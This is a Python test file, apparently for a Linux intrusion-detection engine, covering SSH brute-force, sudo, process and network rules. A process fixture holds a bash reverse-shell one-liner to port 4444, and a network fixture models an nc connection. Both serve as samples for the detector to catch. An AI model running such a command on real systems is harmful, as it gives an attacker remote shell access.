import ast
import hashlib
import os
import unittest
from unittest.mock import patch
from datetime import datetime, timezone, timedelta
from detection.rules import (
    LinuxSSHBruteForceRule,
    LinuxSuspiciousSudoRule,
    LinuxSuspiciousProcessRule,
    LinuxSuspiciousNetworkRule,
)
from detection.detector import DetectionEngine
from detection.models import DetectionResult
from output.builder import DetectionEventBuilder

BASE_TIME = datetime(2026, 10, 11, 21, 0, 0, tzinfo=timezone.utc)


def make_norm_event(idx: int, user: str, ip: str, subtype: str = "ssh_login_failure", time_offset: int = 0) -> dict:
    ts = (BASE_TIME + timedelta(seconds=time_offset)).isoformat()
    return {
        "event_id": f"evt-{idx}",
        "timestamp": ts,
        "agent_id": "test-agent-ubuntu",
        "hostname": "test-ubuntu",
        "os": "Linux",
        "username": user,
        "source_ip": ip,
        "severity": "medium",
        "evidence": {
            "process": "sshd" if "ssh" in subtype else "sudo",
            "auth_status": "failed",
            "event_subtype": subtype,
            "port": 2222
        }
    }

class TestUbuntuDetection(unittest.TestCase):
    def setUp(self):
        self.ssh_rule = LinuxSSHBruteForceRule(failure_threshold=5, window_seconds=60)
        self.sudo_rule = LinuxSuspiciousSudoRule(failure_threshold=3, window_seconds=60)

    def test_four_ssh_events_no_detection(self):
        for i in range(4):
            ev = make_norm_event(i, "admin", "192.168.1.10", time_offset=i*5)
            res = self.ssh_rule.evaluate(ev)
            self.assertIsNone(res)

    def test_fifth_ssh_event_triggers_detection(self):
        for i in range(4):
            ev = make_norm_event(i, "admin", "192.168.1.10", time_offset=i*5)
            self.ssh_rule.evaluate(ev)

        ev5 = make_norm_event(4, "admin", "192.168.1.10", time_offset=20)
        res = self.ssh_rule.evaluate(ev5)

        self.assertIsNotNone(res)
        self.assertTrue(res.detected)
        self.assertEqual(res.detection_type, "brute_force")
        self.assertEqual(res.severity, "high")
        self.assertEqual(res.confidence, 1.0)
        self.assertEqual(res.evidence["failure_count"], 5)
        self.assertEqual(res.evidence["username"], "admin")
        self.assertEqual(res.evidence["source_ip"], "192.168.1.10")

    def test_duplicate_suppression_within_window(self):
        for i in range(5):
            ev = make_norm_event(i, "admin", "192.168.1.10", time_offset=i*2)
            res = self.ssh_rule.evaluate(ev)
        self.assertIsNotNone(res)

        # 6th failure in same window should be suppressed
        ev6 = make_norm_event(5, "admin", "192.168.1.10", time_offset=12)
        res6 = self.ssh_rule.evaluate(ev6)
        self.assertIsNone(res6)

    def test_window_expiration(self):
        for i in range(4):
            ev = make_norm_event(i, "admin", "192.168.1.10", time_offset=i*2)
            self.ssh_rule.evaluate(ev)

        # 5th event after 70 seconds -> earlier 4 events expired
        ev5 = make_norm_event(4, "admin", "192.168.1.10", time_offset=70)
        res = self.ssh_rule.evaluate(ev5)
        self.assertIsNone(res)

    def test_isolation_between_different_ips(self):
        for i in range(4):
            ev1 = make_norm_event(i, "admin", "192.168.1.10", time_offset=i*2)
            self.ssh_rule.evaluate(ev1)

        # 5th event from different IP
        ev_diff = make_norm_event(4, "admin", "10.0.0.50", time_offset=10)
        res = self.ssh_rule.evaluate(ev_diff)
        self.assertIsNone(res)

    def test_suspicious_sudo_rule(self):
        for i in range(2):
            ev = make_norm_event(i, "alice", "127.0.0.1", subtype="sudo_auth_failure", time_offset=i*5)
            res = self.sudo_rule.evaluate(ev)
            self.assertIsNone(res)

        ev3 = make_norm_event(2, "alice", "127.0.0.1", subtype="sudo_auth_failure", time_offset=12)
        res3 = self.sudo_rule.evaluate(ev3)
        self.assertIsNotNone(res3)
        self.assertEqual(res3.detection_type, "suspicious_sudo_activity")
        self.assertEqual(res3.severity, "medium")

    def test_engine_input_immutability(self):
        engine = DetectionEngine()
        ev = make_norm_event(1, "admin", "192.168.1.10")
        original_ev = dict(ev)
        original_evidence = dict(ev["evidence"])

        engine.process_event(ev)
        self.assertEqual(ev, original_ev)
        self.assertEqual(ev["evidence"], original_evidence)


def _fixed_clock(ref: datetime = BASE_TIME + timedelta(hours=1)):
    return lambda: ref


def _make_proc_event(event_id: str, pid: int, name: str = "bash", cmdline: str = "bash -i >& /dev/tcp/10.0.0.5/4444 0>&1") -> dict:
    return {
        "event_id": event_id,
        "timestamp": BASE_TIME.isoformat(),
        "agent_id": "test-agent-ubuntu",
        "hostname": "test-ubuntu",
        "os": "Linux",
        "event_type": "linux_process_event",
        "evidence": {
            "pid": pid,
            "process_name": name,
            "cmdline": cmdline,
            "exe": f"/bin/{name}",
        },
    }


def _make_net_event(event_id: str, local_port: int = 41000, remote_port: int = 4444, state: str = "ESTABLISHED") -> dict:
    return {
        "event_id": event_id,
        "timestamp": BASE_TIME.isoformat(),
        "agent_id": "test-agent-ubuntu",
        "hostname": "test-ubuntu",
        "os": "Linux",
        "event_type": "linux_network_socket",
        "evidence": {
            "protocol": "tcp",
            "local_ip": "192.168.1.20",
            "local_port": local_port,
            "remote_ip": "198.51.100.9",
            "remote_port": remote_port,
            "state": state,
            "pid": 1234,
            "process_name": "nc",
            "process_visibility": "resolved",
        },
    }


class TestUbuntuWP00RuleHardening(unittest.TestCase):
    def test_01_ast_no_duplicate_module_level_classes_or_constants(self):
        rules_path = os.path.abspath(
            os.path.join(os.path.dirname(__file__), "..", "detection", "rules.py")
        )
        with open(rules_path, "r", encoding="utf-8") as f:
            tree = ast.parse(f.read(), filename=rules_path)

        class_counts = {}
        assign_counts = {}
        for node in tree.body:
            if isinstance(node, ast.ClassDef):
                class_counts[node.name] = class_counts.get(node.name, 0) + 1
            elif isinstance(node, ast.Assign):
                for target in node.targets:
                    if isinstance(target, ast.Name):
                        assign_counts[target.id] = assign_counts.get(target.id, 0) + 1
            elif isinstance(node, ast.AnnAssign) and isinstance(node.target, ast.Name):
                assign_counts[node.target.id] = assign_counts.get(node.target.id, 0) + 1

        self.assertEqual(class_counts.get("LinuxSuspiciousProcessRule"), 1)
        self.assertEqual(class_counts.get("LinuxSuspiciousNetworkRule"), 1)
        self.assertEqual(class_counts.get("LinuxSSHBruteForceRule"), 1)
        self.assertEqual(class_counts.get("LinuxSuspiciousSudoRule"), 1)
        self.assertEqual(assign_counts.get("SUSPICIOUS_CMD_PATTERNS"), 1)
        self.assertEqual(assign_counts.get("SUSPICIOUS_SOCKET_PORTS"), 1)
        for name, count in {**class_counts, **assign_counts}.items():
            self.assertEqual(count, 1, f"Duplicate top-level definition: {name}")

    def test_02_same_event_id_replay_suppressed_for_all_four_rules(self):
        ssh_rule = LinuxSSHBruteForceRule(failure_threshold=5, window_seconds=60, clock=_fixed_clock())
        dup_ssh = make_norm_event(999, "admin", "192.168.1.10", time_offset=1)
        for _ in range(6):
            self.assertIsNone(ssh_rule.evaluate(dup_ssh))
        self.assertEqual(ssh_rule.metrics["duplicate_event_id_suppressions"], 5)

        sudo_rule = LinuxSuspiciousSudoRule(failure_threshold=3, window_seconds=60, clock=_fixed_clock())
        dup_sudo = make_norm_event(888, "alice", "127.0.0.1", subtype="sudo_auth_failure", time_offset=1)
        for _ in range(4):
            self.assertIsNone(sudo_rule.evaluate(dup_sudo))
        self.assertEqual(sudo_rule.metrics["duplicate_event_id_suppressions"], 3)

        proc_rule = LinuxSuspiciousProcessRule()
        proc_evt = _make_proc_event("proc-1", pid=501)
        self.assertIsNotNone(proc_rule.evaluate(proc_evt))
        self.assertIsNone(proc_rule.evaluate(proc_evt))
        self.assertEqual(proc_rule.metrics["duplicate_event_id_suppressions"], 1)

        net_rule = LinuxSuspiciousNetworkRule()
        net_evt = _make_net_event("net-1", local_port=45001)
        self.assertIsNotNone(net_rule.evaluate(net_evt))
        self.assertIsNone(net_rule.evaluate(net_evt))
        self.assertEqual(net_rule.metrics["duplicate_event_id_suppressions"], 1)

    def test_03_replay_across_sliding_window_boundaries(self):
        rule = LinuxSSHBruteForceRule(
            failure_threshold=5,
            window_seconds=60,
            max_seen_event_ids=50,
            clock=_fixed_clock(),
        )
        first_ev = make_norm_event(0, "admin", "192.168.1.10", time_offset=0)
        self.assertIsNone(rule.evaluate(first_ev))
        for i in range(1, 4):
            self.assertIsNone(rule.evaluate(make_norm_event(i, "admin", "192.168.1.10", time_offset=i * 5)))
        # Advance watermark past window boundary (t=70 drops t=0 from window)
        self.assertIsNone(rule.evaluate(make_norm_event(4, "admin", "192.168.1.10", time_offset=70)))
        # Replaying expired evt-0 must remain suppressed (both by seen cache and lateness guard)
        self.assertIsNone(rule.evaluate(first_ev))

        # Even if seen cache is evicted, lateness guard still blocks stale cross-window replay
        small_cache_rule = LinuxSSHBruteForceRule(
            failure_threshold=3,
            window_seconds=60,
            max_seen_event_ids=2,
            clock=_fixed_clock(),
        )
        old_ev = make_norm_event(10, "bob", "10.0.0.1", time_offset=0)
        small_cache_rule.evaluate(old_ev)
        small_cache_rule.evaluate(make_norm_event(11, "bob", "10.0.0.1", time_offset=75))
        small_cache_rule.evaluate(make_norm_event(12, "bob", "10.0.0.1", time_offset=80))
        self.assertIsNone(small_cache_rule.evaluate(old_ev))
        self.assertGreaterEqual(small_cache_rule.metrics["rejected_late_events"], 1)

    def test_04_replay_after_entity_cache_eviction_while_event_id_retained(self):
        proc_rule = LinuxSuspiciousProcessRule(max_alerted_keys=2, max_seen_event_ids=10)
        p1 = _make_proc_event("proc-e1", pid=101)
        p2 = _make_proc_event("proc-e2", pid=102)
        p3 = _make_proc_event("proc-e3", pid=103)
        self.assertIsNotNone(proc_rule.evaluate(p1))
        self.assertIsNotNone(proc_rule.evaluate(p2))
        self.assertIsNotNone(proc_rule.evaluate(p3))
        self.assertEqual(len(proc_rule.alerted_keys), 2)
        # Replaying p1 with same event_id stays suppressed via _seen_event_ids
        self.assertIsNone(proc_rule.evaluate(p1))
        # New event_id after entity eviction re-triggers cleanly (documented LRU bound)
        p1_new = _make_proc_event("proc-e1-new", pid=101)
        self.assertIsNotNone(proc_rule.evaluate(p1_new))

        net_rule = LinuxSuspiciousNetworkRule(max_alerted_keys=2, max_seen_event_ids=10)
        n1 = _make_net_event("net-e1", local_port=40001)
        n2 = _make_net_event("net-e2", local_port=40002)
        n3 = _make_net_event("net-e3", local_port=40003)
        self.assertIsNotNone(net_rule.evaluate(n1))
        self.assertIsNotNone(net_rule.evaluate(n2))
        self.assertIsNotNone(net_rule.evaluate(n3))
        self.assertEqual(len(net_rule.alerted_keys), 2)
        self.assertIsNone(net_rule.evaluate(n1))
        n1_new = _make_net_event("net-e1-new", local_port=40001)
        self.assertIsNotNone(net_rule.evaluate(n1_new))

    def test_05_single_group_high_volume_bounds_and_truncation_disclosure(self):
        with self.assertRaises(ValueError):
            LinuxSSHBruteForceRule(failure_threshold=5, max_events_per_group=4)

        rule = LinuxSSHBruteForceRule(
            failure_threshold=5,
            window_seconds=120,
            max_events_per_group=10,
            max_total_events=50,
            clock=_fixed_clock(),
        )
        for i in range(20):
            rule.evaluate(make_norm_event(i, "flood", "10.1.1.1", time_offset=i))
        self.assertEqual(len(rule.state[("flood", "10.1.1.1")]["events"]), 10)
        self.assertEqual(rule._total_retained_events, 10)
        self.assertGreater(rule.metrics["per_group_truncations"], 0)

        # Next alert after suppression expires (at t=125, cutoff=5 <= dropped_latest_t=9)
        # still intersects the truncated burst and must disclose LOWER_BOUND_TRUNCATED.
        alert_res = rule.evaluate(make_norm_event(20, "flood", "10.1.1.1", time_offset=125))
        self.assertIsNotNone(alert_res)
        self.assertTrue(alert_res.evidence["count_truncated"])
        self.assertEqual(alert_res.evidence["count_precision"], "LOWER_BOUND_TRUNCATED")
        self.assertLessEqual(alert_res.evidence["failure_count"], 10)

    def test_06_07_08_09_high_cardinality_aggregate_bounds_ttl_and_pressure(self):
        rule = LinuxSSHBruteForceRule(
            failure_threshold=5,
            window_seconds=60,
            max_state_keys=5,
            max_events_per_group=10,
            max_total_events=12,
            cleanup_interval_seconds=0.01,
            clock=_fixed_clock(),
        )
        # Seed a near-threshold attacker group (4/5 failures)
        for i in range(4):
            self.assertIsNone(
                rule.evaluate(make_norm_event(100 + i, "target", "203.0.113.50", time_offset=20 + i))
            )

        # Flood with 8 noise groups (each 1 event) to exceed max_state_keys=5 and trigger eviction
        for g in range(8):
            rule.evaluate(make_norm_event(200 + g, f"noise{g}", f"10.0.0.{g}", time_offset=25 + g))

        self.assertLessEqual(len(rule.state), 5)
        self.assertLessEqual(rule._total_retained_events, 12)
        # Near-threshold Tier 4 group must survive Tier 1 noise eviction and still fire on 5th failure
        self.assertIn(("target", "203.0.113.50"), rule.state)
        final_res = rule.evaluate(make_norm_event(199, "target", "203.0.113.50", time_offset=35))
        self.assertIsNotNone(final_res)

        # Advance time beyond window so TTL cleanup purges expired groups cleanly
        rule.evaluate(make_norm_event(900, "fresh", "10.9.9.9", time_offset=200))
        rule._cleanup_stale_keys(force=True)
        self.assertIn(("fresh", "10.9.9.9"), rule.state)
        self.assertNotIn(("target", "203.0.113.50"), rule.state)

        # Sudo rule also obeys max_total_events
        sudo_rule = LinuxSuspiciousSudoRule(
            failure_threshold=3,
            window_seconds=60,
            max_state_keys=10,
            max_events_per_group=5,
            max_total_events=6,
            clock=_fixed_clock(),
        )
        for u in range(10):
            sudo_rule.evaluate(
                make_norm_event(300 + u, f"u{u}", "127.0.0.1", subtype="sudo_auth_failure", time_offset=u)
            )
        self.assertLessEqual(sudo_rule._total_retained_events, 6)

    def test_10_out_of_order_and_delayed_events(self):
        rule = LinuxSSHBruteForceRule(failure_threshold=5, window_seconds=60, clock=_fixed_clock())
        offsets = [0, 10, 20, 50, 40]
        res = None
        for idx, off in enumerate(offsets):
            res = rule.evaluate(make_norm_event(idx, "admin", "192.168.1.50", time_offset=off))
        self.assertIsNotNone(res)
        self.assertEqual(res.evidence["failure_count"], 5)

        # Event delayed beyond max_lateness_seconds (60s behind watermark t=50) must be rejected
        too_late = make_norm_event(99, "admin", "192.168.1.50", time_offset=-30)
        self.assertIsNone(rule.evaluate(too_late))
        self.assertEqual(rule.metrics["rejected_late_events"], 1)

    def test_11_future_timestamp_poisoning_blocked(self):
        now = BASE_TIME + timedelta(seconds=30)
        rule = LinuxSSHBruteForceRule(
            failure_threshold=5,
            window_seconds=60,
            max_future_skew_seconds=300.0,
            clock=_fixed_clock(now),
        )
        for i in range(4):
            rule.evaluate(make_norm_event(i, "alice", "10.0.0.2", time_offset=i * 5))

        poison = make_norm_event(50, "attacker", "198.51.100.1", time_offset=86400)
        self.assertIsNone(rule.evaluate(poison))
        self.assertEqual(rule.metrics["rejected_future_events"], 1)
        # Watermark and valid alice state must remain completely intact
        self.assertEqual(rule._max_observed_event_time, BASE_TIME + timedelta(seconds=15))
        res = rule.evaluate(make_norm_event(4, "alice", "10.0.0.2", time_offset=20))
        self.assertIsNotNone(res)

    def test_12_invalid_and_inconsistent_timezone_timestamps(self):
        rule = LinuxSSHBruteForceRule(
            failure_threshold=3,
            window_seconds=60,
            clock=_fixed_clock(datetime(2026, 10, 12, 0, 0, 0, tzinfo=timezone.utc)),
        )
        for bad in (None, "", 12345, "not-a-timestamp"):
            ev = make_norm_event(1, "admin", "10.0.0.1")
            ev["timestamp"] = bad
            with self.assertRaises(ValueError):
                rule.evaluate(ev)

        # Mix UTC 'Z', naive UTC, and +05:30 offset representing consecutive seconds
        ev1 = make_norm_event(1, "tzuser", "10.0.0.5")
        ev1["timestamp"] = "2026-10-11T21:00:00Z"
        ev2 = make_norm_event(2, "tzuser", "10.0.0.5")
        ev2["timestamp"] = "2026-10-11T21:00:05"  # naive UTC
        ev3 = make_norm_event(3, "tzuser", "10.0.0.5")
        ev3["timestamp"] = "2026-10-12T02:30:10+05:30"  # == 21:00:10Z

        self.assertIsNone(rule.evaluate(ev1))
        self.assertIsNone(rule.evaluate(ev2))
        res = rule.evaluate(ev3)
        self.assertIsNotNone(res)

    def test_13_non_regressing_last_alert_time(self):
        rule = LinuxSSHBruteForceRule(failure_threshold=5, window_seconds=60, clock=_fixed_clock())
        key = ("admin", "10.0.0.9")
        for idx, off in enumerate((0, 10, 20, 50, 40)):
            rule.evaluate(make_norm_event(idx, "admin", "10.0.0.9", time_offset=off))
        alert_t = rule.state[key]["last_alert_time"]
        self.assertEqual(alert_t, BASE_TIME + timedelta(seconds=50))

        # Earlier delayed event within window must not pull last_alert_time backward
        rule.evaluate(make_norm_event(6, "admin", "10.0.0.9", time_offset=35))
        self.assertEqual(rule.state[key]["last_alert_time"], alert_t)

    def test_14_complete_reset_state_behavior(self):
        ssh_rule = LinuxSSHBruteForceRule(failure_threshold=3, window_seconds=60, clock=_fixed_clock())
        for i in range(3):
            ssh_rule.evaluate(make_norm_event(i, "admin", "10.0.0.1", time_offset=i))
        ssh_rule.reset_state()
        self.assertEqual(ssh_rule.state, {})
        self.assertEqual(ssh_rule._total_retained_events, 0)
        self.assertEqual(len(ssh_rule._seen_event_ids), 0)
        self.assertIsNone(ssh_rule._max_observed_event_time)
        self.assertTrue(all(v == 0 for v in ssh_rule.metrics.values()))

        # Previously seen event IDs fire cleanly again after full reset
        for i in range(2):
            self.assertIsNone(ssh_rule.evaluate(make_norm_event(i, "admin", "10.0.0.1", time_offset=i)))
        self.assertIsNotNone(ssh_rule.evaluate(make_norm_event(2, "admin", "10.0.0.1", time_offset=2)))

        proc_rule = LinuxSuspiciousProcessRule()
        p_ev = _make_proc_event("proc-reset-1", pid=77)
        self.assertIsNotNone(proc_rule.evaluate(p_ev))
        proc_rule.reset_state()
        self.assertEqual(len(proc_rule.alerted_keys), 0)
        self.assertEqual(len(proc_rule._seen_event_ids), 0)
        self.assertIsNotNone(proc_rule.evaluate(p_ev))

    def test_15_16_detector_revision_determinism_and_legacy_compatibility(self):
        norm_v2 = {
            "event_id": "src-v2-001",
            "timestamp": BASE_TIME.isoformat(),
            "agent_id": "ubuntu-agent-1",
            "hostname": "ubuntu-host",
            "os": "Linux",
            "evidence": {"schema_version": "2.0", "channel": "auth.log", "channel_epoch": 1},
        }
        r1 = LinuxSSHBruteForceRule(failure_threshold=3, window_seconds=60, clock=_fixed_clock())
        r2 = LinuxSSHBruteForceRule(failure_threshold=3, window_seconds=60, clock=_fixed_clock())
        r_diff = LinuxSSHBruteForceRule(failure_threshold=4, window_seconds=60, clock=_fixed_clock())

        res1 = res2 = res_diff = None
        for i in range(4):
            ev = make_norm_event(i, "admin", "10.0.0.1", time_offset=i)
            out1 = r1.evaluate(ev)
            out2 = r2.evaluate(ev)
            out3 = r_diff.evaluate(ev)
            if out1:
                res1 = out1
            if out2:
                res2 = out2
            if out3:
                res_diff = out3

        d1 = DetectionEventBuilder.build(norm_v2, res1)
        d2 = DetectionEventBuilder.build(norm_v2, res2)
        d_diff = DetectionEventBuilder.build(norm_v2, res_diff)
        self.assertEqual(d1.detector_version, "2.0.0")
        self.assertEqual(d1.detector_revision, d2.detector_revision)
        self.assertEqual(d1.detection_event_id, d2.detection_event_id)
        self.assertNotEqual(d1.detector_revision, d_diff.detector_revision)
        self.assertNotEqual(d1.detection_event_id, d_diff.detection_event_id)

        # Changing suspicious_ports changes network rule revision
        n1 = LinuxSuspiciousNetworkRule(suspicious_ports={4444})
        n2 = LinuxSuspiciousNetworkRule(suspicious_ports={8443})
        self.assertNotEqual(n1.get_rules_digest(), n2.get_rules_digest())

        # Legacy V1 schema preserves pipe detection ID formula and legacy 1.0.0 default builder behavior
        norm_v1 = {
            "event_id": res1.source_event_id,
            "timestamp": BASE_TIME.isoformat(),
            "agent_id": "ubuntu-agent-1",
            "hostname": "ubuntu-host",
            "os": "Linux",
        }
        d_v1 = DetectionEventBuilder.build(norm_v1, res1)
        expected_v1 = hashlib.sha256(
            f"ubuntu-agent-1|{res1.source_event_id}|{res1.detection_type}|{res1.detector_name}".encode("utf-8")
        ).hexdigest()
        self.assertEqual(d_v1.detection_event_id, expected_v1)

        legacy_res = DetectionResult(
            detected=True,
            detection_type="brute_force",
            confidence=1.0,
            severity="high",
            detector_name="linux_ssh_bruteforce_rule",
            source_event_id="src-v1-001",
            evidence={"attempts": 5},
        )
        built_legacy = DetectionEventBuilder.build(
            {**norm_v1, "event_id": "src-v1-001"},
            legacy_res,
        )
        self.assertEqual(built_legacy.detector_version, "1.0.0")

    def test_17_settings_env_parameters_consumed_by_runtime_detectors_and_manifests(self):
        import config.settings as settings_mod

        env_overrides = {
            "UBUNTU_DETECTION_MAX_STATE_KEYS": "7",
            "UBUNTU_DETECTION_MAX_EVENTS_PER_GROUP": "11",
            "UBUNTU_DETECTION_MAX_TOTAL_EVENTS": "19",
            "UBUNTU_DETECTION_MAX_SEEN_EVENT_IDS": "9",
            "UBUNTU_DETECTION_MAX_ALERTED_KEYS": "3",
            "UBUNTU_DETECTION_CLEANUP_INTERVAL_SECONDS": "1.25",
            "UBUNTU_DETECTION_MAX_FUTURE_SKEW_SECONDS": "45.0",
        }
        orig_cfg = settings_mod.config
        engine_default = DetectionEngine()

        with patch.dict(os.environ, env_overrides):
            custom_settings = settings_mod.Settings()

        try:
            settings_mod.config = custom_settings
            engine_custom = DetectionEngine()
        finally:
            settings_mod.config = orig_cfg

        ssh_c, sudo_c, proc_c, net_c = engine_custom.rules[:4]
        ssh_d, sudo_d, proc_d, net_d = engine_default.rules[:4]

        # All 7 config attributes consumed by runtime detector instances
        for rule_c in (ssh_c, sudo_c):
            self.assertEqual(rule_c.max_state_keys, 7)
            self.assertEqual(rule_c.low_watermark, 5)
            self.assertEqual(rule_c.max_events_per_group, 11)
            self.assertEqual(rule_c.max_total_events, 19)
            self.assertEqual(rule_c.max_seen_event_ids, 9)
            self.assertEqual(rule_c.cleanup_interval_seconds, 1.25)
            self.assertEqual(rule_c.max_future_skew_seconds, 45.0)
        for snap_c in (proc_c, net_c):
            self.assertEqual(snap_c.max_alerted_keys, 3)
            self.assertEqual(snap_c.max_seen_event_ids, 9)

        # Behavior check 1: max_future_skew_seconds=45s rejects event at wall_now+60s while default accepts it
        now_ts = datetime.now(timezone.utc)
        near_future_ev = make_norm_event(7001, "skewuser", "10.2.2.2")
        near_future_ev["timestamp"] = (now_ts + timedelta(seconds=60)).isoformat()
        self.assertIsNone(ssh_c.evaluate(near_future_ev))
        self.assertEqual(ssh_c.metrics["rejected_future_events"], 1)
        ssh_d.evaluate(near_future_ev)
        self.assertEqual(ssh_d.metrics["rejected_future_events"], 0)
        ssh_d.reset_state()

        # Behavior check 2: snapshot LRU bounds (max_alerted_keys=3, max_seen_event_ids=9)
        for pid in range(1, 11):
            proc_c.evaluate(_make_proc_event(f"cfg-p-{pid}", pid=pid))
        self.assertEqual(len(proc_c.alerted_keys), 3)
        self.assertEqual(len(proc_c._seen_event_ids), 9)
        proc_c.reset_state()

        for lp in range(50001, 50006):
            net_c.evaluate(_make_net_event(f"cfg-n-{lp}", local_port=lp))
        self.assertEqual(len(net_c.alerted_keys), 3)
        net_c.reset_state()

        # Manifest & revision identity check across all 4 rules (custom Settings vs default)
        v2_base = {
            "event_id": "src-cfg-1",
            "timestamp": BASE_TIME.isoformat(),
            "agent_id": "ubuntu-agent-cfg",
            "hostname": "ubuntu-cfg-host",
            "os": "Linux",
            "evidence": {"schema_version": "2.0", "channel": "auth.log", "channel_epoch": 1},
        }
        ssh_res_c = ssh_res_d = None
        for i in range(5):
            ev = make_norm_event(8000 + i, "cfgadmin", "10.3.3.3", time_offset=i)
            ev["timestamp"] = (now_ts - timedelta(seconds=30 - i)).isoformat()
            ssh_res_c = ssh_c.evaluate(ev) or ssh_res_c
            ssh_res_d = ssh_d.evaluate(ev) or ssh_res_d
        built_ssh_c = DetectionEventBuilder.build(v2_base, ssh_res_c)
        built_ssh_d = DetectionEventBuilder.build(v2_base, ssh_res_d)
        self.assertNotEqual(built_ssh_c.detector_revision, built_ssh_d.detector_revision)
        self.assertEqual(
            built_ssh_c.evidence["detector_manifest"]["detector_config"]["max_total_events"],
            19,
        )
        self.assertEqual(
            built_ssh_c.evidence["detector_manifest"]["detector_config"]["max_future_skew_seconds"],
            45.0,
        )

        sudo_res_c = sudo_res_d = None
        for i in range(3):
            ev = make_norm_event(8100 + i, "cfgsudo", "127.0.0.1", subtype="sudo_auth_failure", time_offset=i)
            ev["timestamp"] = (now_ts - timedelta(seconds=20 - i)).isoformat()
            sudo_res_c = sudo_c.evaluate(ev) or sudo_res_c
            sudo_res_d = sudo_d.evaluate(ev) or sudo_res_d
        built_sudo_c = DetectionEventBuilder.build(v2_base, sudo_res_c)
        built_sudo_d = DetectionEventBuilder.build(v2_base, sudo_res_d)
        self.assertNotEqual(built_sudo_c.detector_revision, built_sudo_d.detector_revision)

        proc_res_c = proc_c.evaluate(_make_proc_event("cfg-proc-rev", pid=901))
        proc_res_d = proc_d.evaluate(_make_proc_event("cfg-proc-rev", pid=901))
        built_proc_c = DetectionEventBuilder.build(v2_base, proc_res_c)
        built_proc_d = DetectionEventBuilder.build(v2_base, proc_res_d)
        self.assertNotEqual(built_proc_c.detector_revision, built_proc_d.detector_revision)
        self.assertEqual(built_proc_c.evidence["detector_manifest"]["detector_config"]["max_alerted_keys"], 3)

        net_res_c = net_c.evaluate(_make_net_event("cfg-net-rev", local_port=51001))
        net_res_d = net_d.evaluate(_make_net_event("cfg-net-rev", local_port=51001))
        built_net_c = DetectionEventBuilder.build(v2_base, net_res_c)
        built_net_d = DetectionEventBuilder.build(v2_base, net_res_d)
        self.assertNotEqual(built_net_c.detector_revision, built_net_d.detector_revision)
        self.assertEqual(built_net_c.evidence["detector_manifest"]["detector_config"]["max_seen_event_ids"], 9)

    def test_18_strict_aggregate_cap_when_max_total_events_below_max_events_per_group(self):
        # Single active group only (eviction excludes active_key):
        # max_total_events (8) < max_events_per_group (100) must still hold strictly.
        ssh_rule = LinuxSSHBruteForceRule(
            failure_threshold=5,
            window_seconds=120,
            max_events_per_group=100,
            max_total_events=8,
            clock=_fixed_clock(),
        )
        for i in range(25):
            ssh_rule.evaluate(make_norm_event(9000 + i, "single", "192.0.2.10", time_offset=i))
            actual_total = sum(len(g["events"]) for g in ssh_rule.state.values())
            self.assertEqual(len(ssh_rule.state), 1)
            self.assertEqual(ssh_rule._total_retained_events, actual_total)
            self.assertLessEqual(actual_total, 8)
        self.assertEqual(ssh_rule._total_retained_events, 8)
        self.assertGreater(ssh_rule.metrics["per_group_truncations"], 0)

        # Confirm same strict aggregate invariant on Sudo rule when max_total_events (6) < max_events_per_group (100)
        sudo_rule = LinuxSuspiciousSudoRule(
            failure_threshold=3,
            window_seconds=120,
            max_events_per_group=100,
            max_total_events=6,
            clock=_fixed_clock(),
        )
        for i in range(20):
            sudo_rule.evaluate(
                make_norm_event(9500 + i, "singlesudo", "127.0.0.1", subtype="sudo_auth_failure", time_offset=i)
            )
            actual_total = sum(len(g["events"]) for g in sudo_rule.state.values())
            self.assertEqual(len(sudo_rule.state), 1)
            self.assertEqual(sudo_rule._total_retained_events, actual_total)
            self.assertLessEqual(actual_total, 6)
        self.assertEqual(sudo_rule._total_retained_events, 6)

    def test_19_openssh_invalid_user_and_failed_password_same_attempt_counted_once(self):
        # Real OpenSSH sequence: one login attempt emits both Invalid user and Failed password
        # from the same (process, pid, username, source_ip, port).
        ssh_rule = LinuxSSHBruteForceRule(failure_threshold=5, window_seconds=60, clock=_fixed_clock())

        def make_ssh_attempt_pair(attempt_idx: int, pid: int, port: int, offset: int, user: str = "w9-test-nonexistent", proc: str = "sshd-session"):
            ts = (BASE_TIME + timedelta(seconds=offset)).isoformat()
            inv = {
                "event_id": f"evt-inv-{attempt_idx}",
                "timestamp": ts,
                "agent_id": "test-agent-ubuntu",
                "hostname": "test-ubuntu",
                "os": "Linux",
                "username": user,
                "source_ip": "127.0.0.1",
                "severity": "medium",
                "evidence": {
                    "process": proc,
                    "pid": pid,
                    "auth_status": "failed",
                    "event_subtype": "ssh_invalid_user",
                    "port": port,
                },
            }
            fail = {
                "event_id": f"evt-fail-{attempt_idx}",
                "timestamp": ts,
                "agent_id": "test-agent-ubuntu",
                "hostname": "test-ubuntu",
                "os": "Linux",
                "username": user,
                "source_ip": "127.0.0.1",
                "severity": "medium",
                "evidence": {
                    "process": proc,
                    "pid": pid,
                    "auth_status": "failed",
                    "event_subtype": "ssh_login_failure",
                    "port": port,
                },
            }
            return inv, fail

        # 3 attempts => 6 raw log lines, must NOT trigger threshold=5 (only 3 attempts)
        for idx in range(3):
            inv, fail = make_ssh_attempt_pair(idx, pid=7040 + idx, port=43864 + idx, offset=idx * 2)
            self.assertIsNone(ssh_rule.evaluate(inv))
            self.assertIsNone(ssh_rule.evaluate(fail))

        # 4th attempt => 8 raw log lines, still below threshold=5
        inv4, fail4 = make_ssh_attempt_pair(3, pid=7043, port=43867, offset=8)
        self.assertIsNone(ssh_rule.evaluate(inv4))
        self.assertIsNone(ssh_rule.evaluate(fail4))

        # 5th attempt => triggers brute_force with failure_count=5
        inv5, fail5 = make_ssh_attempt_pair(4, pid=7044, port=43868, offset=10)
        res_inv5 = ssh_rule.evaluate(inv5)
        self.assertIsNotNone(res_inv5)
        self.assertEqual(res_inv5.evidence["failure_count"], 5)
        # Companion Failed password for the 5th attempt must NOT double-count to 6
        self.assertIsNone(ssh_rule.evaluate(fail5))

    def test_20_distinct_password_failures_same_session_and_standalone_invalid_user(self):
        # Multiple distinct password failures inside the SAME SSH session (same pid & port)
        # MUST each count toward the threshold.
        ssh_rule = LinuxSSHBruteForceRule(failure_threshold=5, window_seconds=60, clock=_fixed_clock())
        base_ev = lambda idx, subtype, offset, pid=8000, port=50000: {
            "event_id": f"sess-{idx}",
            "timestamp": (BASE_TIME + timedelta(seconds=offset)).isoformat(),
            "agent_id": "test-agent-ubuntu",
            "hostname": "test-ubuntu",
            "os": "Linux",
            "username": "ghost",
            "source_ip": "192.0.2.9",
            "severity": "medium",
            "evidence": {
                "process": "sshd-session",
                "pid": pid,
                "auth_status": "failed",
                "event_subtype": subtype,
                "port": port,
            },
        }
